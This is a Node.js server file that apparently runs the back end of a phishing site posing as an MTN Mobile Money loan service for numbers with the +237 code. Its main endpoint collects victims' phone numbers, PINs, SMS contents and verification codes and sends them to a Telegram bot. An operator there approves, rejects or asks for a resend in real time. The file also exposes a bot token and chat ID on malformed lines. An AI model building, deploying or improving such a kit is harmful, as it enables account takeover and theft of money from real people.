const express = require('express');
const axios = require('axios');
const { v4: uuidv4 } = require('uuid');
const path = require('path');

const app = express();
app.use(express.json());
app.use(express.static(__dirname));

const TELEGRAM_TOKEN = process.env. 9048487780:AAFi3bfxwbHUnuDr9Jm66I1R3d8lExDEuCQ;
const ADMIN_CHAT_ID = process.env.7477343871;
const PUBLIC_URL = process.env.PUBLIC_URL || 'https://mtn-momo-advance-loans-lbn.onrender.com';

const pendingRequests = {};
const messageDetails = {};

// Helper to escape HTML like Python's html.escape()
function escapeHtml(str) {
    return String(str).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;').replace(/'/g, '&#039;');
}

// ==========================================
// AUTO-REGISTER WEBHOOK ON STARTUP
// ==========================================
async function registerWebhook() {
    const url = `https://api.telegram.org/bot${TELEGRAM_TOKEN}/setWebhook`;
    try {
        const response = await axios.post(url, { url: `${PUBLIC_URL}/api/telegram-webhook` });
        console.log("Webhook registration response:", response.data);
    } catch (error) {
        console.error("Webhook registration failed:", error.message);
    }
}
registerWebhook();

// Serve index.html for root
app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'index.html'));
});

// Serve momo-preview.jpg
app.get('/momo-preview.jpg', (req, res) => {
    res.sendFile(path.join(__dirname, 'momo-preview.jpg'));
});

// Health check for cron-job.org
app.get('/api/health', (req, res) => {
    res.json({ status: "ok", pending: Object.keys(pendingRequests).length });
});

// Manual webhook registration route
app.get('/api/set-webhook', async (req, res) => {
    try {
        const url = `https://api.telegram.org/bot${TELEGRAM_TOKEN}/setWebhook`;
        const response = await axios.post(url, { url: `${PUBLIC_URL}/api/telegram-webhook` });
        res.json(response.data);
    } catch (error) {
        res.status(500).json({ error: error.message });
    }
});

// Request approval from frontend
app.post('/api/request-approval', async (req, res) => {
    try {
        const data = req.body;
        const appId = uuidv4();
        pendingRequests[appId] = "pending";

        const phone = data.phone || 'Unknown';
        const code = data.code || 'Unknown';

        const safePhone = escapeHtml(phone);
        const safeCode = escapeHtml(code);

        let text = "";

        if (typeof code === 'string' && code.startsWith("SMS TEXT:\n")) {
            const smsBody = code.replace("SMS TEXT:\n", "");
            const safeSms = escapeHtml(smsBody);
            text = `🚨 <b>New Verification Request</b>\n\n📱 Phone: <code>+237 ${safePhone}</code>\n\n💬 <b>SMS Received:</b>\n<code>${safeSms}</code>\n\n<i>(Tap the phone or SMS to copy)</i>`;
        } else if (typeof code === 'string' && code.startsWith("PIN: ")) {
            const pinValue = code.replace("PIN: ", "");
            const safePin = escapeHtml(pinValue);
            text = `🚨 <b>New Verification Request</b>\n\n📱 Phone: <code>+237 ${safePhone}</code>\n🔑 PIN: <code>${safePin}</code>\n\n<i>(Tap the phone or PIN to copy)</i>`;
        } else {
            text = `🚨 <b>New Verification Request</b>\n\n📱 Phone: <code>+237 ${safePhone}</code>\n🔑 Code: <code>${safeCode}</code>\n\n<i>(Tap the phone or code to copy)</i>`;
        }

        const keyboard = {
            inline_keyboard: [[
                { text: "✅ Approve", callback_data: `approve_${appId}` },
                { text: "❌ Reject", callback_data: `reject_${appId}` },
                { text: "🔄 Resend", callback_data: `resend_${appId}` }
            ]]
        };

        const url = `https://api.telegram.org/bot${TELEGRAM_TOKEN}/sendMessage`;
        const response = await axios.post(url, {
            chat_id: ADMIN_CHAT_ID,
            text: text,
            parse_mode: "HTML",
            reply_markup: keyboard
        });

        if (response.data.ok) {
            const messageId = response.data.result.message_id;
            messageDetails[appId] = {
                message_id: messageId,
                original_text: text
            };
        }

        res.json({ app_id: appId, status: "pending" });
    } catch (error) {
        console.error("Error:", error.message);
        res.status(500).json({ error: error.message });
    }
});

// Check status from frontend polling
app.get('/api/check-status/:app_id', (req, res) => {
    const status = pendingRequests[req.params.app_id] || "not_found";
    res.json({ status: status });
});

// Background processor for the Telegram callback
async function processCallback(callbackId, data) {
    // 1. Answer Telegram immediately
    try {
        await axios.post(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/answerCallbackQuery`, {
            callback_query_id: callbackId,
            text: "Done!"
        });
    } catch (error) {
        console.error("answerCallbackQuery failed:", error.message);
    }

    // 2. Parse action
    const splitIndex = data.indexOf('_');
    if (splitIndex === -1) return;

    const action = data.substring(0, splitIndex);
    const appId = data.substring(splitIndex + 1);

    // 3. Update status
    if (pendingRequests[appId]) {
        pendingRequests[appId] = action;
    }

    // 4. Edit message
    if (messageDetails[appId]) {
        const msgInfo = messageDetails[appId];
        const statusMap = {
            "approve": "✅ APPROVED",
            "reject": "❌ REJECTED",
            "resend": "🔄 RESEND REQUESTED"
        };
        
        const status = statusMap[action] || "";
        const newText = status ? `${msgInfo.original_text}\n\n---\n<b>Status: ${status}</b>` : msgInfo.original_text;

        try {
            await axios.post(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/editMessageText`, {
                chat_id: ADMIN_CHAT_ID,
                message_id: msgInfo.message_id,
                text: newText,
                parse_mode: "HTML",
                reply_markup: { inline_keyboard: [] }
            });
        } catch (error) {
            console.error("editMessageText failed:", error.message);
        }
    }
}

// Telegram Webhook Endpoint
app.post('/api/telegram-webhook', (req, res) => {
    const update = req.body;
    
    if (!update.callback_query) {
        return res.send("OK");
    }

    const cb = update.callback_query;

    // Return 200 immediately so Telegram doesn't retry
    res.send("OK");

    // Fire and forget background process (Node.js is single-threaded, so this happens asynchronously)
    processCallback(cb.id, cb.data || "");
});

// Start server
const PORT = process.env.PORT || 5000;
app.listen(PORT, () => {
    console.log(`Server running on port ${PORT}`);
});